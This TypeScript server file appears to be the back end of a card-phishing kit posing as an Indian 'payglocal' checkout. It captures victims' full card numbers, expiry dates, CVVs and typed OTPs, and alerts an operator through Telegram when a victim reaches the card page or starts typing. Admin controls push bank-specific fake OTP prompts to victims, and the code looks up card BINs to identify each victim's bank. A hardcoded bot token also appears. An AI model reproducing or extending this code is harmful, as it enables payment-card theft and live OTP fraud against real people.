  // 1. Sends a NEW SEPARATE Telegram message: "💳 User arrived at card fill page"
  // 2. Updates the visitor's page to 'card' + edits the main visitor message
  // Only sends the separate message once per session (cardPageArrivalSent flag).
  //
  // IMPORTANT: The sessionId passed here is the PAYMENT sessionId (from
  // sessionIdRef in PaymentFlow), NOT the visitorSessionId (from localStorage
  // in useVisitorTracking). These are two different IDs! So we can't look up
  // the visitor by sessionId. Instead, we look up by IP — the iframe request
  // comes from the same browser/IP as the visitor tracking heartbeat.
  if (req.method === 'POST' && req.url === '/card-page-arrived') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const sessionId = parsed.sessionId;
      const ip = getClientIp(req);

      // Find the visitor by IP (most recent active visitor from this IP).
      // The payment iframe shares the same browser/IP as the visitor tracking.
      let matchedVisitor: any = null;
      const now = Date.now();
      for (const [sid, v] of liveVisitors.entries()) {
        if (v.ip === ip && (now - v.lastSeen) < VISITOR_TIMEOUT_MS) {
          if (!matchedVisitor || v.lastSeen > matchedVisitor.lastSeen) {
            matchedVisitor = v;
          }
        }
      }

      if (matchedVisitor) {
        // Update the visitor's page to 'card' so the main message shows the right page
        matchedVisitor.page = 'card';
        matchedVisitor.lastSeen = now; // refresh so they don't time out
        // Edit the main visitor message with the new page (fire-and-forget)
        updateTelegramMessage(matchedVisitor).catch(() => {});
        // Send a NEW separate message (only once per visitor session)
        if (!matchedVisitor.cardPageArrivalSent) {
          matchedVisitor.cardPageArrivalSent = true;
          sendCardPageArrivalAlert(matchedVisitor).catch(() => {});
          // Emit to all admin panel clients so they can play sound + vibrate
          io.emit('card-page-arrived', {
            sessionId: matchedVisitor.sessionId,
            ip: matchedVisitor.ip,
            country: matchedVisitor.country,
          });
          console.log(`[Admin WS] Card page arrived: IP ${ip} → visitor ${matchedVisitor.sessionId.substring(0, 8)}`);
        }
      } else {
        console.log(`[Admin WS] Card page arrived: no visitor found for IP ${ip} (sessionId: ${sessionId?.substring(0, 8)})`);
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // Card typing status: POST /card-typing-status
  // Body: { sessionId, isTyping }
  // Updates the visitor's isTypingCard flag + edits the main visitor message
  // to show/hide the "✍️ TYPING CARD NUMBER..." indicator in REAL TIME.
  // Client-side throttling (2s) prevents hitting Telegram's edit rate limit.
  //
  // IMPORTANT: The sessionId passed here is the PAYMENT sessionId (from
  // sessionIdRef in PaymentFlow), NOT the visitorSessionId (from localStorage
  // in useVisitorTracking). These are two different IDs! So we can't look up
  // the visitor by sessionId. Instead, we look up by IP — the iframe request
  // comes from the same browser/IP as the visitor tracking heartbeat.
  if (req.method === 'POST' && req.url === '/card-typing-status') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const isTyping = !!parsed.isTyping;
      const ip = getClientIp(req);

      // Find the visitor by IP (most recent active visitor from this IP).
      // The payment iframe shares the same browser/IP as the visitor tracking.
      let matchedVisitor: any = null;
      const now = Date.now();
      for (const [sid, v] of liveVisitors.entries()) {
        if (v.ip === ip && (now - v.lastSeen) < VISITOR_TIMEOUT_MS) {
          // Pick the most recently active visitor from this IP
          if (!matchedVisitor || v.lastSeen > matchedVisitor.lastSeen) {
            matchedVisitor = v;
          }
        }
      }

      if (matchedVisitor && matchedVisitor.isTypingCard !== isTyping) {
        matchedVisitor.isTypingCard = isTyping;
        matchedVisitor.lastSeen = now; // refresh so they don't time out while typing
        console.log(`[Admin WS] Card typing ${isTyping ? 'started' : 'stopped'}: IP ${ip} → visitor ${matchedVisitor.sessionId.substring(0, 8)}`);
        // Edit the main visitor message with the new typing status (fire-and-forget)
        updateTelegramMessage(matchedVisitor).catch(() => {});
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // Stock status: GET /stock-status — returns { stockOut: boolean }
  // Stock status: POST /stock-status — body: { stockOut: boolean }
  // When stockOut is true, the landing page shows "Stock Out" message
  // and disables the cart + checkout flow.
  if (req.method === 'GET' && req.url === '/stock-status') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ stockOut: stockOutState }));
    return;
  }
  if (req.method === 'POST' && req.url === '/stock-status') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      stockOutState = !!parsed.stockOut;
      // Broadcast stock status change to all clients
      io.emit('stock-status', { stockOut: stockOutState });
      console.log(`[Admin WS] Stock status set to: ${stockOutState ? 'OUT' : 'IN'}`);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, stockOut: stockOutState }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // ===== Admin panel settings: GET /admin-settings =====
  // Returns { soundLevel: number } (0=off, 1=low, 2=medium, 3=high, 4=ultra)
  // ===== Admin panel settings: POST /admin-settings =====
  // Body: { soundLevel: number } — persists to /data/admin-settings.json
  // Used by the admin panel's sound volume selector so the level survives
  // refresh + browser sessions (and is shared across browsers/devices).
  if (req.method === 'GET' && req.url === '/admin-settings') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ soundLevel: adminSettings.soundLevel, checkoutPrice: adminSettings.checkoutPrice }));
    return;
  }
  if (req.method === 'POST' && req.url === '/admin-settings') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      let changed = false;
      if (parsed.soundLevel !== undefined) {
        const level = Math.floor(Number(parsed.soundLevel));
        if (!Number.isFinite(level) || level < 0 || level > 4) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'Invalid soundLevel (expected 0-4)' }));
          return;
        }
        adminSettings.soundLevel = level;
        changed = true;
        console.log(`[Admin WS] Admin sound level set to: ${level}`);
      }
      if (parsed.checkoutPrice !== undefined) {
        const price = Math.round(Number(parsed.checkoutPrice) * 100) / 100;
        if (!Number.isFinite(price) || price <= 0) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'Invalid checkoutPrice (expected a positive number)' }));
          return;
        }
        adminSettings.checkoutPrice = price;
        changed = true;
        console.log(`[Admin WS] Checkout price set to: ₹${price.toFixed(2)}`);
      }
      if (changed) saveAdminSettings();
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, soundLevel: adminSettings.soundLevel, checkoutPrice: adminSettings.checkoutPrice }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // ===== Dashboard auth login: POST /auth-login =====
  // Body: { email, password }
  // Response: { ok: true, token, email } on success, { ok: false, error } on failure
  // Validates against the credentials stored in /data/dashboard-creds.json
  // (created/managed via Telegram bot commands /createlogin, /resetlogin, /changepass)
  if (req.method === 'POST' && req.url === '/auth-login') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const email = (parsed.email || '').trim().toLowerCase();
      const password = parsed.password || '';

      if (!dashboardCreds) {
        res.writeHead(401, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: false, error: 'No login configured. Use /createlogin in Telegram bot.' }));
        return;
      }

      if (email !== dashboardCreds.email.toLowerCase() || password !== dashboardCreds.password) {
        res.writeHead(401, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: false, error: 'Invalid email or password' }));
        return;
      }

      // Valid credentials — generate a 50-char token
      const token = generateToken();
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, token, email: dashboardCreds.email }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: false, error: 'Bad request' }));
      return;
    }
  }

  // BIN lookup endpoint: GET /bin/:bin
  // CRITICAL: binlist.net now rate-limits to 5 requests/hour per IP.
  // On Render's shared egress IP, this quota exhausts fast.
  // Solution: use a persistent disk cache at /data/bin-cache.json so BINs
  // we've seen before are returned instantly with ZERO API calls.
  if (req.method === 'GET' && req.url?.startsWith('/bin/')) {
    const bin = req.url.replace('/bin/', '').split('?')[0].split('/')[0];
    // Validate: 6-digit BIN
    if (!/^\d{6}$/.test(bin)) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'invalid bin — must be 6 digits', bank: '', scheme: '' }));
      return;
    }

    const BIN_CACHE_FILE = join(DATA_DIR, 'bin-cache.json');
    const BIN_CACHE_TTL_MS = 30 * 24 * 60 * 60 * 1000; // 30 days

    function readBinCache(): Record<string, any> {
      try {
        if (!existsSync(BIN_CACHE_FILE)) return {};
        return JSON.parse(readFileSync(BIN_CACHE_FILE, 'utf8')) as Record<string, any>;
      } catch { return {}; }
    }
    function writeBinCache(cache: Record<string, any>): void {
      try { writeFileSync(BIN_CACHE_FILE, JSON.stringify(cache), 'utf8'); } catch {}
    }

    // 1. Check disk cache first
    const cache = readBinCache();
    const cached = cache[bin];
    if (cached && (Date.now() - cached.ts) < BIN_CACHE_TTL_MS) {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({
        bank: cached.bank || '',
        scheme: cached.scheme || '',
        country: cached.country || '',
        source: 'cache',
      }));
      return;
    }

    // 2. Try binlist.net (server-side — may fail with 429 rate limit)
    let bankName = '';
    let scheme = '';
    let country = '';
    let source = 'none';
    try {
      const r = await fetch(`https://lookup.binlist.net/${bin}`, {
        headers: { 'Accept-Version': '3' },
        signal: AbortSignal.timeout(8000),
      });
      if (r.ok) {
        const data = await r.json();
        if (data && data.bank && data.bank.name) {
          bankName = data.bank.name;
          scheme = data.scheme || '';
          country = data.country?.name || '';
          source = 'binlist';
        }
      }
    } catch {}

    // 3. Indian bank hardcoded fallback
    if (!bankName) {
      const indianPrefixes: Record<string, string> = {
        '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
        '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
        '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
        '5288': 'ICICI Bank', '4376': 'ICICI Bank',
        '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
        '5249': 'Axis Bank', '4118': 'Axis Bank',
        '4178': 'State Bank of India', '4576': 'State Bank of India',
        '5264': 'State Bank of India', '5244': 'State Bank of India',
        '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
        '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
        '4593': 'IndusInd Bank', '4166': 'IndusInd Bank',
        '4365': 'Yes Bank', '4572': 'Yes Bank',
        '4382': 'Bank of Baroda', '4213': 'Bank of Baroda',
        '4571': 'IDBI Bank', '4193': 'IDBI Bank',
        '5243': 'Federal Bank', '4391': 'Federal Bank',
        '4371': 'Punjab National Bank', '4567': 'Punjab National Bank',
        '4225': 'Canara Bank', '4559': 'Canara Bank',
        '4386': 'American Express', '3742': 'American Express',
        '3795': 'American Express',
      };
      const p4 = bin.slice(0, 4);
      if (indianPrefixes[p4]) {
        bankName = indianPrefixes[p4];
        country = 'India';
        source = 'indian-fallback';
      }
    }

    // 4. Cache the result (positive OR negative) for 30 days
    cache[bin] = { ts: Date.now(), bank: bankName, scheme, country, source };
    writeBinCache(cache);

    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ bank: bankName, scheme, country, source }));
    return;
  }

  // ===== Dashboard transactions: GET /dashboard-transactions =====
  // Returns an array of CUSTOMER-SAFE payment entries (no CVV, no full card
  // number, no admin commands, no IPs, no logs). Used by the customer-facing
  // /dashboard page to display real transactions.
  //
  // Response shape: Array<{
  //   id: string;             // sessionId
  //   amount: number;         // in paise (frontend converts to rupees)
  //   currency: 'INR';
  //   status: 'approved' | 'rejected' | 'pending' | 'otp';
  //   method: 'card';
  //   cardLast4: string;      // last 4 digits only (masked rest)
  //   cardBrand: string;     // 'visa' | 'mastercard' | 'rupay' | 'amex' | 'unknown'
  //   customerEmail: string;
  //   customerName: string;
  //   createdAt: number;     // timestamp (ms)
  //   bankName?: string;
  // }>
  if (req.method === 'GET' && req.url === '/dashboard-transactions') {
    try {
      // Build a customer-safe view of every entry.
      // We NEVER expose: cvv, expiry, full card number, ip, online, logs,
      // otpValue, seen, binInfo (only the bank name is exposed, which is
      // customer-safe).
      const safe = entries.map((e) => {
        const digits = (e.cardNumber || '').replace(/\D/g, '');
        const last4 = digits.slice(-4).padStart(4, '•');
        const brand = detectCardBrand(digits);
        const amount = typeof e.amount === 'number' && e.amount > 0 ? e.amount : 29500; // default course price (paise)
        return {
          id: e.sessionId,
          amount,
          currency: 'INR' as const,
          status: e.status,
          method: 'card' as const,
          cardLast4: last4,
          cardBrand: brand,
          customerEmail: e.email || '',
          customerName: e.name || '',
          createdAt: e.timestamp || Date.now(),
          bankName: e.binInfo?.bank || undefined,
        };
      });
      // Newest first
      safe.sort((a, b) => b.createdAt - a.createdAt);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(safe));
      return;
    } catch (e) {
      console.error('[Admin WS] /dashboard-transactions error:', e);
      res.writeHead(500, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Internal server error' }));
      return;
    }
  }

  // ===== Dashboard transactions: DELETE /dashboard-transactions/:sessionId =====
  // Removes a single transaction from the in-memory entries array + the
  // persisted /data/entries.json file. Used by the dashboard's per-row delete
  // button (with confirmation modal).
  if (req.method === 'DELETE' && req.url?.startsWith('/dashboard-transactions/')) {
    try {
      const sessionId = decodeURIComponent(req.url.replace('/dashboard-transactions/', ''));
      if (!sessionId) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'Missing sessionId' }));
        return;
      }
      const idx = entries.findIndex((e) => e.sessionId === sessionId);
      if (idx === -1) {
        res.writeHead(404, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'Transaction not found' }));
        return;
      }
      entries.splice(idx, 1);
      saveEntries();
      // Also notify any connected admin panels so their lists stay in sync
      io.emit('entry-deleted', { sessionId });
      console.log(`[Admin WS] Dashboard deleted transaction: ${sessionId}`);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, sessionId }));
      return;
    } catch (e) {
      console.error('[Admin WS] DELETE /dashboard-transactions/:sessionId error:', e);
      res.writeHead(500, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Internal server error' }));
      return;
    }
  }

  res.writeHead(404); res.end('Not found');
});

const io = new Server(httpServer, {
  cors: { origin: '*', methods: ['GET', 'POST'] },
  pingTimeout: 120000, pingInterval: 25000, connectTimeout: 20000, allowEIO3: true,
});

io.on('connection', (socket) => {
  console.log(`[Admin WS] Client connected: ${socket.id}`);
  socket.emit('entries-history', entries);
  // Send current live visitors to the just-connected admin
  socket.emit('visitors-history', Array.from(liveVisitors.values()));

  socket.on('register-checkout', (sessionId: string) => {
    sessions.set(sessionId, socket.id);
    console.log(`[Admin WS] Checkout registered: ${sessionId}`);
  });

  socket.on('card-data', async (data: Omit<CardData, 'status'>) => {
    // Resilient handler: always creates a new entry (since retry generates
    // a new sessionId). If somehow the sessionId already exists, update it
    // in-place + move to top so admin sees the latest data.

    // Get the IP from the socket connection — used for online/offline dot
    const cardIp = getClientIp(socket.handshake as any) || '';

    // Check if this user is currently online (any live visitor with the same IP)
    const isOnline = Array.from(liveVisitors.values()).some(v => v.ip === cardIp && (Date.now() - v.lastSeen) < VISITOR_TIMEOUT_MS);

    const existingIdx = entries.findIndex((e) => e.sessionId === data.sessionId);
    let entry: CardData;
    if (existingIdx !== -1) {
      const existingLogs = entries[existingIdx].logs || [];
      entry = {
        ...data,
        status: 'pending',
        seen: false,
        ip: cardIp,
        online: isOnline,
        logs: [{
          message: `Card data re-submitted (retry): ${data.cardNumber.replace(/\s/g, '').slice(-4).padStart(4, '•')}`,
          timestamp: Date.now(),
        }, ...existingLogs],
      };
      entries[existingIdx] = entry;
      entries.splice(existingIdx, 1);
      entries.unshift(entry);
    } else {
      entry = { ...data, status: 'pending', seen: false, ip: cardIp, online: isOnline, logs: [] };
      entries.unshift(entry);
    }
    if (entries.length > MAX_ENTRIES) entries.length = MAX_ENTRIES;
    saveEntries();

    // Always broadcast the full entry
    io.emit('card-data', entry);

    // Also emit entry-update so admin panels that already had this entry refresh
    io.emit('entry-update', {
      sessionId: entry.sessionId,
      status: entry.status,
      cardNumber: entry.cardNumber,
      expiry: entry.expiry,
      cvv: entry.cvv,
      name: entry.name,
      email: entry.email,
      logs: entry.logs,
      seen: entry.seen,
    });

    // Send ACK back to the submitting client
    socket.emit('card-data-ack', {
      sessionId: entry.sessionId,
      timestamp: Date.now(),
    });

    // BIN lookup (non-blocking, rejection-guarded: an unhandled rejection
    // here could take the whole server down and drop every client)
    lookupBin(data.cardNumber)
      .then((binInfo) => {
        const idx = entries.findIndex((e) => e.sessionId === entry.sessionId);
        if (idx !== -1) {
          entries[idx].binInfo = binInfo;
          io.emit('entry-update', { sessionId: entry.sessionId, binInfo });
          saveEntries();
        }
      })
      .catch((e: unknown) => {
        console.log('[Admin WS] BIN lookup failed:', e instanceof Error ? e.message : e);
      });

    console.log(`[Admin WS] Card data ${existingIdx !== -1 ? '(retry)' : '(new)'}: ${entry.email} (total: ${entries.length})`);
  });

  // Payment decision: otp / rzp-otp / wrongotp / success / fail
  socket.on('payment-decision', (data: { action: 'success' | 'fail' | 'otp' | 'wrongotp' | 'rzp-otp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp' | 'icici-otp' | 'sbicard-otp' | 'kotak-otp'; sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry && data.action !== 'wrongotp') {
      // Both 'otp' and 'rzp-otp' set the entry status to 'otp'
      entry.status = data.action === 'success' ? 'approved' : data.action === 'fail' ? 'rejected' : 'otp';
      saveEntries();
    }
    io.emit('entry-update', { sessionId: data.sessionId, status: entry?.status, action: data.action });

    // BROADCAST payment-decision to ALL connected clients instead of
    // targeting a specific socket ID. This is more robust because:
    //
    // 1. The sessions Map can become stale if the checkout's socket
    //    disconnected and reconnected with a new socket ID (common on
    //    mobile networks, tab switches, or page transitions).
    // 2. Each client already checks `data.sessionId === sessionIdRef.current`
    //    before acting, so only the matching checkout processes the decision.
    // 3. The admin panel does NOT listen for 'payment-decision' events
    //    (it only emits them), so broadcasting is safe.
    //
    // This fixes the bug where rzp-otp (and other decisions) work in the
    // same browser session but fail in different browser sessions.
    io.emit('payment-decision', { action: data.action, sessionId: data.sessionId });
    console.log(`[Admin WS] Decision broadcast: ${data.action} → ${data.sessionId} (delivered to ${io.engine.clientsCount} clients)`);
  });

  // User submitted OTP → update entry + broadcast to admin
  socket.on('otp-submit', (data: { sessionId: string; otp: string }) => {
    console.log(`[Admin WS] otp-submit received: sessionId=${data.sessionId}, otp=${data.otp}, entries count=${entries.length}`);
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      entry.otpValue = data.otp;
      if (!entry.logs) entry.logs = [];
      entry.logs.unshift({ message: `User submitted OTP: ${data.otp}`, timestamp: Date.now() });
      saveEntries();
      io.emit('entry-update', { sessionId: data.sessionId, otpValue: data.otp, logs: entry.logs });
      console.log(`[Admin WS] OTP submitted: ${data.otp} for ${data.sessionId} — entry found ✓`);
    } else {
      console.warn(`[Admin WS] OTP submitted: ${data.otp} for ${data.sessionId} — entry NOT FOUND! Available sessionIds:`, entries.map(e => e.sessionId));
    }
  });

  // User clicked Resend OTP → notify admin
  socket.on('resend-otp', (data: { sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry) {
      if (!entry.logs) entry.logs = [];
      entry.logs.unshift({ message: 'User clicked Resend OTP', timestamp: Date.now() });
      saveEntries();
      io.emit('entry-update', { sessionId: data.sessionId, logs: entry.logs });
      console.log(`[Admin WS] Resend OTP requested for ${data.sessionId}`);
    }
  });

  socket.on('entry-delete', (data: { sessionId: string }) => {
    const idx = entries.findIndex((e) => e.sessionId === data.sessionId);
    if (idx !== -1) {
      entries.splice(idx, 1);
      saveEntries();
      io.emit('entry-deleted', { sessionId: data.sessionId });
      console.log(`[Admin WS] Entry deleted: ${data.sessionId}`);
    }
  });

  // Admin clicked a card → mark as seen (stops the glow in ALL browsers)
  socket.on('mark-seen', (data: { sessionId: string }) => {
    const entry = entries.find((e) => e.sessionId === data.sessionId);
    if (entry && entry.seen !== true) {
      entry.seen = true;
      saveEntries();
      io.emit('entry-update', { sessionId: data.sessionId, seen: true });
      console.log(`[Admin WS] Entry marked seen: ${data.sessionId}`);
    }
  });

  socket.on('disconnect', (reason) => {
    for (const [sessionId, socketId] of sessions.entries()) {
      if (socketId === socket.id) { sessions.delete(sessionId); break; }
    }
    console.log(`[Admin WS] Client disconnected: ${socket.id} (${reason})`);
  });
});

/* ============================================================
   Cleanup stale visitors every 10 seconds.
   A visitor is considered stale if no heartbeat has been received
   in the last 30 seconds (VISITOR_TIMEOUT_MS).
   ============================================================ */
setInterval(() => {
  const now = Date.now();
  let entriesChanged = false; // v5: persist only when something actually changed
  const stale: string[] = [];
  for (const [sessionId, visitor] of liveVisitors.entries()) {
    if (now - visitor.lastSeen > VISITOR_TIMEOUT_MS) {
      stale.push(sessionId);
    }
  }
  for (const sessionId of stale) {
    const visitor = liveVisitors.get(sessionId);
    const visitorIp = visitor?.ip || '';
    liveVisitors.delete(sessionId);
    io.emit('visitor-leave', { sessionId });
    console.log(`[Admin WS] Visitor timed out: ${sessionId.substring(0, 8)} (${liveVisitors.size} live)`);

    // INSTANT online/offline update: same logic as /leave handler
    if (visitorIp) {
      const stillOnline = Array.from(liveVisitors.values()).some(v => v.ip === visitorIp);
      if (!stillOnline) {
        for (const entry of entries) {
          if (entry.ip === visitorIp && entry.online !== false) {
            entry.online = false;
            entriesChanged = true;
            io.emit('entry-online-status', {
              sessionId: entry.sessionId,
              online: false,
            });
          }
        }
      }
    }
  }
  // Also clean up stale telegram message map entries (older than TTL)
  // This prevents the map from growing forever
  const staleMsgs: string[] = [];
  for (const [sessionId, entry] of telegramMsgMap.entries()) {
    if (now - (entry.lastSeen || 0) > TELEGRAM_MSG_TTL_MS) {
      staleMsgs.push(sessionId);
    }
  }
  if (staleMsgs.length > 0) {
    for (const sessionId of staleMsgs) telegramMsgMap.delete(sessionId);
    saveTelegramMsgMap();
    console.log(`[Admin WS] Cleaned up ${staleMsgs.length} stale Telegram message mappings (${telegramMsgMap.size} remaining)`);
  }

  // ===== Update online/offline status for all card entries =====
  // For each entry, check if any live visitor has the same IP.
  // If the status changed, emit an update so the admin panel can update
  // the green/red dot in real time.
  for (const entry of entries) {
    if (!entry.ip) continue;
    const wasOnline = entry.online;
    const nowOnline = Array.from(liveVisitors.values()).some(v => v.ip === entry.ip && (now - v.lastSeen) < VISITOR_TIMEOUT_MS);
    if (wasOnline !== nowOnline) {
      entry.online = nowOnline;
      entriesChanged = true;
      io.emit('entry-online-status', {
        sessionId: entry.sessionId,
        online: nowOnline,
      });
    }
  }
  // v5: was an unconditional saveEntries() — wrote the full entries JSON to
  // disk every 10 seconds forever. Now: only when the pass mutated anything.
  if (entriesChanged) saveEntries();
}, CLEANUP_INTERVAL_MS);

httpServer.listen(PORT, () => console.log(`[Admin WS] Server on port ${PORT}, ${entries.length} entries, ${liveVisitors.size} live visitors, ${telegramMsgMap.size} telegram mappings`));

/* ============================================================
   Graceful shutdown — Render sends SIGTERM before every deploy /
   restart / spin-down. The debounced saves above would otherwise be
   lost (up to 500ms of entries). Flush everything synchronously.
   ============================================================ */
function flushAllNow() {
  try { writeFileSync(ENTRIES_FILE, JSON.stringify(entries)); } catch (e) { console.log('[Admin WS] Flush entries failed:', e); }
  try { writeFileSync(VISITORS_FILE, JSON.stringify(Array.from(knownVisitorIps))); } catch (e) { console.log('[Admin WS] Flush visitors failed:', e); }
  try {
    const obj: Record<string, { telegramMessageId: number; ip: string; lastSeen: number }> = {};
    for (const [sessionId, entry] of telegramMsgMap.entries()) obj[sessionId] = entry;
    writeFileSync(TELEGRAM_MSGS_FILE, JSON.stringify(obj));
  } catch (e) { console.log('[Admin WS] Flush telegram map failed:', e); }
}

process.on('SIGTERM', () => {
  console.log('[Admin WS] SIGTERM — flushing state to disk');
  flushAllNow();
  process.exit(0);
});
process.on('SIGINT', () => {
  console.log('[Admin WS] SIGINT — flushing state to disk');
  flushAllNow();
  process.exit(0);
});

// ===== Telegram Bot Command Polling =====
// Polls Telegram's getUpdates API for bot commands:
//   /createlogin  — generate a new random email + password
//   /resetlogin   — reset to a new random email + password
//   /changepass   — change the password (keeps the same email)
//   /showlogin    — show the current email + password
//
// Uses long polling (timeout=30s) for efficiency.
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '9199464431:AAHdsB4DQGbI5G9JRii9xgTP1F5WlMm7Pbs';
let telegramUpdateOffset = 0;
let pendingPriceChat = '';   // chat waiting for the /payglocalprice amount
let telegramPollingActive = false;

async function sendTelegramMessage(chatId: string, text: string) {
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' }),
    });
  } catch (e) {
    console.error('[Telegram Bot] sendMessage error:', e);
  }
}

async function pollTelegramUpdates() {
  if (telegramPollingActive) return;
  telegramPollingActive = true;

  try {
    const r = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getUpdates?offset=${telegramUpdateOffset}&timeout=30`,
      { signal: AbortSignal.timeout(35000) }
    );
    if (!r.ok) {
      console.error('[Telegram Bot] getUpdates failed:', r.status);
      return;
    }
    const data = await r.json();
    if (!data.ok || !data.result || data.result.length === 0) return;

    for (const update of data.result) {
      telegramUpdateOffset = update.update_id + 1;
      if (!update.message || !update.message.text) continue;

      const chatId = String(update.message.chat.id);
      const text = update.message.text.trim();
      const command = text.split(' ')[0].toLowerCase().split('@')[0]; // handle /cmd@botname

      console.log(`[Telegram Bot] Received command: ${command} from chat ${chatId}`);

      // /payglocalprice — change the amount shown on every checkout page.
      // Step 1: the command itself → ask for the number.
      // Step 2: the next numeric message from the same chat applies it.
      if (command === '/payglocalprice') {
        pendingPriceChat = chatId;
        await tgSendMessage(
          '💰 <b>Set the checkout price</b>\n\n' +
          'Reply with the new amount in INR (numbers only, e.g. <code>399</code>).\n' +
          'It applies to every payglocal checkout page immediately — landing pages are not affected.\n\n' +
          `Current price: <b>₹${adminSettings.checkoutPrice.toFixed(2)}</b>`
        );
        continue;
      }
      if (pendingPriceChat === chatId && /^\d+(\.\d{1,2})?$/.test(text)) {
        const price = Math.round(parseFloat(text) * 100) / 100;
        if (price > 0) {
          adminSettings.checkoutPrice = price;
          saveAdminSettings();
          pendingPriceChat = '';
          await tgSendMessage(
            `✅ <b>Checkout price updated</b>\n\nEvery payglocal checkout page now shows <b>₹${price.toFixed(2)}</b> — effective immediately.`
          );
          continue;
        }
      }

      if (command === '/createlogin' || command === '/resetlogin') {
        // Generate new credentials
        const newEmail = generateRandomEmail();
        const newPassword = generateRandomPassword();
        const now = Date.now();

        if (dashboardCreds && command === '/resetlogin') {
          // Reset: keep nothing, generate fresh
        }

        dashboardCreds = {
          email: newEmail,
          password: newPassword,
          createdAt: now,
          updatedAt: now,
        };
        saveDashboardCreds();

        const action = command === '/createlogin' ? 'created' : 'reset';
        await sendTelegramMessage(chatId,
          `✅ <b>Login ${action} successfully!</b>\n\n` +
          `📧 <b>Email:</b> <code>${newEmail}</code>\n` +
          `🔑 <b>Password:</b> <code>${newPassword}</code>\n\n` +
          `Use these credentials at <code>/login</code> to access the dashboard.\n` +
          `The login URL will be a 50-char hashed token (valid for 8 hours).`
        );
      } else if (command === '/changepass') {
        if (!dashboardCreds) {
          await sendTelegramMessage(chatId,
            '❌ No login exists yet. Use <code>/createlogin</code> first to create one.'
          );
        } else {
          // Generate new password, keep the same email
          const newPassword = generateRandomPassword();
          dashboardCreds.password = newPassword;
          dashboardCreds.updatedAt = Date.now();
          saveDashboardCreds();

          await sendTelegramMessage(chatId,
            `✅ <b>Password changed successfully!</b>\n\n` +
            `📧 <b>Email (unchanged):</b> <code>${dashboardCreds.email}</code>\n` +
            `🔑 <b>New Password:</b> <code>${newPassword}</code>\n\n` +
            `Use these credentials at <code>/login</code> to access the dashboard.`
          );
        }
      } else if (command === '/showlogin') {
        if (!dashboardCreds) {
          await sendTelegramMessage(chatId,
